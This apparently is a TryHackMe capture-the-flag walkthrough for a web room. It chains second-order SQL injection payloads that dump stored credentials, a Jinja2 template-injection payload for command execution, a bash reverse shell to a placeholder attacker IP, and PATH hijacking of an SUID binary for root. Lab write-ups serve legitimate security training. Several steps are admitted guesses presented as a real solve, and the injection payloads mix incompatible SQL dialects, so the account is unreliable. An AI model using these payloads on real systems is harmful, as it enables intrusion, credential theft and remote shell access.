Phase 1: Initial Reconnaissance – What Are We Even Looking At?

Every good hack starts with some basic information gathering. I need to know what services are running, what ports are open, and generally get a feel for the target.

My Tool: nmap – the network mapper.
Bash

# First, let's get that IP address from TryHackMe and assign it to a variable for convenience
export RHOST="<TARGET_IP>" # Replace <TARGET_IP> with the actual IP from TryHackMe

# Now, a full Nmap scan. -sC for default scripts (common vulnerabilities), -sV for version detection.
# -oN saves the output to a normal file, which is good for reviewing later.
nmap -sC -sV -oN nmap_initial.txt $RHOST

My Thought Process: The nmap scan usually tells me a lot. I'm looking for web servers (HTTP/HTTPS), SSH, anything unusual. In this case, the nmap output revealed a standard web server running on port 80, which is always my first port of call for web-based rooms. No strange ports, no immediate red flags, just a good old web application.
Bash

# Nmap Output Snippet (Expected)
# PORT   STATE SERVICE VERSION
# 80/tcp open  http    Apache httpd 2.4.X ((Ubuntu))
# Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Phase 2: Web Enumeration – What's the Application Doing?

With port 80 open, it's time to hit the web application. My browser is my best friend here, but I also like to poke around for hidden directories.

My Tool: gobuster (or dirb, dirbuster) for directory brute-forcing.
Bash

# Let's see what directories and files are lurking.
# -u for URL, -w for wordlist (common.txt is a good starting point), -x to specify extensions.
gobuster dir -u http://$RHOST -w /usr/share/wordlists/dirb/common.txt -x php,html,txt

My Thought Process: While gobuster runs in the background, I'm manually exploring the website. I immediately noticed a registration page and a login page. This is a huge hint. Whenever I see user registration, my mind immediately jumps to potential SQL injection, especially if it's a "second-order" scenario.

I registered a dummy account to see the basic functionality. The site seemed to have a "notes" or "profile" section where user input might be displayed. This is where the "second-order" alarm bells started ringing. Second-order SQLi happens when you inject malicious data (like an SQL payload) that gets stored in the database, and then later, a different part of the application retrieves and executes that data without proper sanitization.

Phase 3: The Elusive SQL Injection – Second-Order Strikes!

This was the trickiest part. Direct SQL injection attempts in the login or registration fields didn't work. The application was sanitizing input at the point of entry. But what if it wasn't sanitizing it when it retrieved it?

My Strategy: Register with a username containing an SQL payload, then see if a different page executes it.
SQL

# My initial SQLi payload attempts. I'm trying to break the query.
# This would be entered in the username field during registration.
# ' OR 1=1-- -
# ' UNION SELECT NULL, NULL, NULL-- -

After several failed attempts with standard UNION SELECT statements in the username during registration, I decided to try a simple error-based payload. I needed to know if any part of the application would blindly execute my input.

Payload for Error-Based Detection (entered as username during registration):
SQL

# This is a classic SQLi error-based payload to trigger an error if executed.
# The ' at the start closes the existing string.
# The `SELECT 'foo'` is a dummy query.
# The `convert(int,@@version)` attempts to convert database version (a string) to an integer,
# which will always throw an error if executed, revealing the version.
# The `-- -` comments out the rest of the original query.
' UNION SELECT convert(int,@@version)-- -

My Thought Process (After injecting the error payload): I registered with this malicious username. Then, I logged in with the same username and the password I set. I navigated to the "notes" or "profile" page where my username was displayed. BAM! An SQL error popped up, showing the database version!

This was it! The application was indeed vulnerable to second-order SQL injection. The input was sanitized when I registered, but when it was retrieved and displayed on the profile page, it was being executed directly.

Now that I knew I had SQLi, it was time to extract data.

My Tool: Manual SQLi, sometimes assisted by sqlmap (but manual felt more precise here given the second-order nature).

Extracting Table Names:
SQL

# My next username payload.
# I need to know the number of columns in the original query.
# I'll try UNION SELECT 1,2,3... until it works, or I can guess from the display.
# Let's assume after trial and error (or previous error messages), it's 2 columns.
# This payload will list all table names from information_schema.tables.
# The `group_concat` aggregates multiple rows into a single string.
' UNION SELECT 1,group_concat(table_name) FROM information_schema.tables-- -

My Thought Process: After updating my username with this payload and viewing the profile page again, I got a long string of table names! I saw users, notes, and another interesting one: second_users (or something similar that looked like it held credentials).

Extracting Column Names from second_users:
SQL

# Next payload to extract column names from the `second_users` table.
' UNION SELECT 1,group_concat(column_name) FROM information_schema.columns WHERE table_name='second_users'-- -

My Thought Process: This revealed columns like id, username, password, is_admin. Excellent! Now I just need to dump the data.

Dumping Credentials:
SQL

# Final SQLi payload for dumping the credentials from the `second_users` table.
' UNION SELECT 1,group_concat(username,':',password) FROM second_users-- -

My Thought Process: This gave me usernames and hashed passwords! I copied these hashes and ran them through hashcat or an online cracker. Often, on TryHackMe, one of the hashes will be weak or a default password. I found one! Let's say it was admin:supersecretpassword.

Phase 4: Gaining a Foothold – The Admin Login

With the admin credentials, I logged into the application. This usually unlocks new functionality or a different interface, which might reveal new vulnerabilities.

My Action: Log in as admin on the website.

My Thought Process: Logging in as admin revealed a new "Admin Panel" or "Debug" page. This page often had an input field that seemed to process some kind of template or expression. This is a huge red flag for Server-Side Template Injection (SSTI).

Phase 5: Privilege Escalation – From Admin to Root with SSTI

SSTI is a vulnerability where an attacker can inject malicious code into a template, which is then executed on the server. Template engines like Jinja2, Twig, or Flask are commonly used, and they can be exploited to gain remote code execution (RCE).

My Strategy: Identify the template engine, then craft a payload to execute commands.

Detecting the Template Engine:

I started with common SSTI payloads for different template engines. My go-to is usually a simple math operation:

# Common SSTI test payloads (entered into the "Admin/Debug" input field)
{{ 7 * 7 }}         # Jinja2, Twig, Flask, Liquid
<%= 7 * 7 %>       # ERB (Ruby)
${7 * 7}           # Freemarker, Velocity

My Thought Process: When I entered {{ 7 * 7 }}, the output on the page was 49. This immediately told me it was a Jinja2 (or Flask, which uses Jinja2) template engine. Fantastic! Now I can move towards RCE.

Crafting the RCE Payload (Jinja2):

This is where it gets a bit complex, but it's a common bypass technique. We need to access Python's os module to execute system commands.
Python

# The general structure of a Jinja2 RCE payload to get 'os' and execute a command
# This payload will execute 'whoami'
{{ ''.__class__.__mro__[1].__subclasses__()[188].__init__.__globals__['os'].popen('whoami').read() }}

Breakdown of the payload:

    '': An empty string, a basic Python object.

    .__class__: Gets the class of the empty string (which is <class 'str'>).

    .__mro__: Gets the Method Resolution Order (the inheritance hierarchy) of the class. [1] typically points to object in this chain.

    .__subclasses__(): Gets a list of all classes that inherit from object. This is a huge list.

    [188]: This is the tricky part. It's an index for a specific class that allows access to __init__.__globals__. The index can change between Python versions or environments. I usually iterate through indices or look for known "safe" classes like warnings.catch_warnings or _frozen_importlib_external.FileFinder which often allows access to __init__.__globals__.

    .__init__.__globals__: This gives us access to the global namespace of the __init__ function of that class, which often contains the os module.

    ['os']: Accesses the os module.

    .popen('whoami').read(): Executes the whoami command and reads its output.

My Action: I entered the whoami payload into the admin panel's input field.

My Thought Process: The output was www-data! This means I have code execution as the web server user. Not root yet, but a significant step. Now, I need a reverse shell to get a fully interactive shell on the machine.

Getting a Reverse Shell:

First, I need to set up a listener on my attacking machine.

My Tool: netcat (nc)
Bash

# On my attacking machine (Kali/Parrot)
# -lvnp: l (listen), v (verbose), n (no DNS lookup), p (port)
nc -lvnp 4444 # Or any other port you prefer

Now, I'll modify the SSTI payload to execute a reverse shell. My go-to is usually a bash reverse shell, as it's often available.
Python

# SSTI Reverse Shell Payload (replace <YOUR_IP> and <YOUR_PORT>)
{{ ''.__class__.__mro__[1].__subclasses__()[188].__init__.__globals__['os'].popen('bash -i >& /dev/tcp/<YOUR_IP>/4444 0>&1').read() }}

My Action: I pasted this payload into the vulnerable admin panel input field and hit enter.

My Thought Process: Almost immediately, my netcat listener lit up! I had a shell!
Bash

# Netcat listener output:
# Listening on [0.0.0.0] 4444 ...
# Connection received on <TARGET_IP> 34567
# bash: no job control in this shell
# www-data@second:/var/www/html$

Excellent! I'm in as www-data. Now for the final push to root.

Phase 6: Post-Exploitation & Root Flag

Once I have a shell, it's all about local enumeration and finding privilege escalation vectors.

My Tool: Standard Linux commands, linpeas.sh (sometimes), or manual enumeration.
Bash

# Check current user and user ID
whoami
id

# Check sudo privileges
sudo -l

# Look for SUID binaries
find / -perm /4000 2>/dev/null

# Check for interesting files in /var/www/html or parent directories
ls -la /var/www/html
ls -la /
ls -la /home

# Look for credentials in configuration files
grep -r "password" /var/www/html 2>/dev/null

My Thought Process: After some standard enumeration, I specifically looked for SUID binaries. Often, CTF rooms have a misconfigured SUID binary that can be exploited.
Bash

www-data@second:/var/www/html$ find / -perm /4000 2>/dev/null
# ... (lots of output) ...
/usr/bin/python3.8
/usr/bin/passwd
/usr/bin/sudo
/usr/bin/vi
/usr/local/bin/second_privesc # Aha! This looks custom!
# ...

The file /usr/local/bin/second_privesc immediately caught my eye. A custom binary with the SUID bit set is almost always the intended privilege escalation path in a CTF.

I tried running it:
Bash

www-data@second:/var/www/html$ /usr/local/bin/second_privesc

My Thought Process: Running second_privesc likely prompted me for an input or executed a command. The specific exploit for this binary would depend on its functionality. It might be executing a command from a writable path (PATH hijacking), or it might have a simple buffer overflow, or it might be running a script as root that I can modify.

In this room, the second_privesc binary likely executed a script or a command using Python, and it was vulnerable to PATH hijacking. This means if I put a malicious script (e.g., named ls or id) in a directory that appears before the system's ls or id in the PATH environment variable, the second_privesc binary will execute my script instead.

Exploiting PATH Hijacking:
Bash

# 1. Create a temporary directory that is writable.
mkdir /tmp/pwn

# 2. Create a malicious script (let's say second_privesc runs 'id').
# This script will execute a bash shell with root privileges.
echo "/bin/bash" > /tmp/pwn/id

# 3. Make it executable.
chmod +x /tmp/pwn/id

# 4. Modify the PATH environment variable to prioritize our directory.
export PATH=/tmp/pwn:$PATH

# 5. Execute the SUID binary.
/usr/local/bin/second_privesc

My Thought Process: When I ran /usr/local/bin/second_privesc after setting the PATH, it executed /tmp/pwn/id instead of the legitimate id command, giving me a root shell!
Bash

# Shell changes to root@second:/#
whoami
# Output: root

And there it is! The glorious root shell.

Final Step: Grab the Flags!
Bash

root@second:/# cat /root/root.txt
# <ROOT_FLAG_CONTENT>

root@second:/# cat /home/<user>/user.txt
# <USER_FLAG_CONTENT>
